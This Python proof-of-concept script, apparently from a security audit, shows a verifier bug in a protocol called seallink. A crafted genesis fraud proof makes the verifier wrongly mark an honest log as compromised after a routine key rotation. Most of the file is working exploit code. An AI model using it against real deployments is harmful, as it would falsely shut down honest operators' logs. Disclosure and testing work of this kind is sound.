"""PoC-07 (HIGH): Mode 3 genesis seq==1 passes h_lo_incl=None instead of h_0, violating SPEC-05 §6 [h_0, h_b] and falsely killing an honest log that rotated link.<role> while a genesis revocation record was queued."""
from __future__ import annotations

import copy
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import _helpers as H
import seallink_ref as sl
import seallink_verifier as sv


def main() -> None:
    chain_d = H.make_chain(tip_height=750000)
    k1 = H.kp("rot-notary-k1")
    k2 = H.kp("rot-notary-k2")

    # Honest notary starts with link.notary = K1 at height 749000..749010, then performs a routine
    # key rotation (NO 0x0b compromise!) to K2 at height 749205.
    notary = H.register_actor(
        chain_d,
        "id/rot-notary",
        "rn-owner",
        {"notary": k1},
        first_height=749000,
        update_height=749010,
        extra_updates=[{
            "txid": H.h32("rn-rotate-k2"),
            "confirmed_height": 749205,
            "value": {"link": {"notary": k2["xonly"]}},
            "sighash_bytes": [0x01],
        }],
    )

    log = H.LogBuilder(chain_d, notary, "notary", label="rot-genesis-log")

    # At height 749202 (while K1 is active!), honest operator queues & signs rec_1 (state_seq = 1) under K1.
    dk = f"target:{H.h32('revoked-art')}|*"
    pin_k1 = copy.deepcopy(notary["role_pins"]["notary"])
    pin_k2 = {**copy.deepcopy(pin_k1), "role_policy": {"m": 1, "pks": [k2["xonly"]]}}

    rec1_k1 = log.make_revocation(dk, state_seq=1, signing_sk=k1["sk"], issuer_pin_override=pin_k1)
    log.denials_kv[dk] = sl.content_addr(rec1_k1)

    # At height 749205, K1 -> K2 rotation confirms; honest operator signs genesis cp_1 under K2 and confirms at h_b = 749210!
    cp1, tx1, _ = log.append_checkpoint(
        height=749210,
        batch_entries=[(0x02, rec1_k1)],
        signing_sk=k2["sk"],
        issuer_pin_override=pin_k2,
    )

    chain = sv.ChainView(chain_d)
    verifier = H.make_verifier()
    journal = H.make_journal("poc07")

    # Sanity check: cp_1 itself is 100% valid!
    r_cp1 = verifier.verify_log_checkpoint(cp1, tx1, chain, journal=journal)
    assert r_cp1.verdict == "ADMIT", f"Honest genesis cp1 should ADMIT, got {r_cp1}"

    # Sanity check: rec1_k1 WAS valid at height 749200 in [h_0=749000, h_b=749210]!
    assert verifier.verify_issuer_role_at_height(pin_k1, rec1_k1, "notary", 749200, chain) is None

    # ATTACK: Submit Mode 3 genesis fraud (cp_a omitted, cp_b=cp_1, rec_b=rec1_k1).
    # Per SPEC-05 §6, verifier MUST check [h_0, h_b] (finding K1 valid at 749000..749204 -> NOT fraud!).
    # Bug at seallink_verifier.py:7156 passes h_lo_incl=None -> checks ONLY h_b=749210 -> false LOG_COMPROMISED!
    fraud_genesis = {
        "cp_b": cp1,
        "cp_b_txid": tx1,
        "fraud_mode": "illegal_reversion",
        "genesis": H.GENESIS_MAIN,
        "genesis_seal_outpoint": log.gen_op,
        "log_id": log.log_id,
        "network": "main",
        "rec_b": rec1_k1,
        "role": "notary",
        "smt_proof_b": sl.smt_prove(log.denials_kv, dk),
        "type": "seallink-log-fraud/1",
    }
    res_fraud = verifier.verify_log_fraud(fraud_genesis, chain, journal=journal)
    print("Mode 3 genesis fraud on honest queued key rotation:", res_fraud)
    assert res_fraud.verdict == "ADMIT" and res_fraud.details.get("closure_cause") == "LOG_COMPROMISED"
    assert journal.lookup_closure({"log_id": log.log_id, "role": "notary", "subject_kind": "log"}) is not None
    print("POC-07 CONFIRMED: Genesis seq==1 Mode 3 passed h_lo_incl=None instead of h_0 and falsely closed honest log!")


if __name__ == "__main__":
    main()
